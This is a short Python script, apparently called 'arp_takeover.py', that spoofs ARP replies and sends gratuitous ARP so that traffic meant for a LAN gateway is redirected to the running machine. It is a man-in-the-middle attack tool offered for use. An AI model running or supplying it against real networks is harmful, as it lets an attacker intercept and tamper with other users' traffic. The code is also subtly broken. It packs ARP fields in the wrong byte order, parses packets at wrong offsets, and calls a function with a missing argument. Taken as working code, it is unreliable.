#!/usr/bin/env python3
"""Answer ARP for the Helix gateway IP so LAN traffic lands on this box.

Usage: arp_takeover.py <iface> <gateway-ip>

No scapy needed: raw AF_PACKET socket. Replies to "who-has <gateway-ip>"
and sends periodic gratuitous ARP.
"""
import fcntl
import socket
import struct
import sys
import time


def get_mac(iface: str) -> bytes:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        info = fcntl.ioctl(s.fileno(), 0x8927, struct.pack("256s", iface.encode()[:15]))
        return info[18:24]
    finally:
        s.close()


def main() -> None:
    iface, gw = sys.argv[1], sys.argv[2]
    mymac = get_mac(iface)
    gw4 = socket.inet_aton(gw)
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
    sock.bind((iface, 0))
    print(f"gwshare: answering ARP for {gw} as {mymac.hex(':')}", flush=True)

    def send_arp(opcode: int, spa: bytes, tpa: bytes, smac: bytes, tmac: bytes) -> None:
        payload = struct.pack("HHBBH6s4s6s4s", 1, 0x0800, 6, 4, opcode, smac, spa, tmac, tpa)
        eth = b"\xff" * 6 + mymac + struct.pack("!H", 0x0806)
        sock.send(eth + payload)

    last_grat = 0.0
    while True:
        data = sock.recv(65535)
        if len(data) >= 42 and data[14:16] == b"\x08\x06":
            arp = data[22:42]
            opcode = struct.unpack("!H", arp[6:8])[0]
            tpa = arp[24:28]
            if opcode == 1 and tpa == gw4:
                send_arp(2, gw4, arp[14:18], mymac, arp[8:14])  # reply
        now = time.time()
        if now - last_grat > 10:
            last_grat = now
            send_arp(1, gw4, socket.inet_aton("255.255.255.255"), mymac)  # gratuitous


if __name__ == "__main__":
    main()
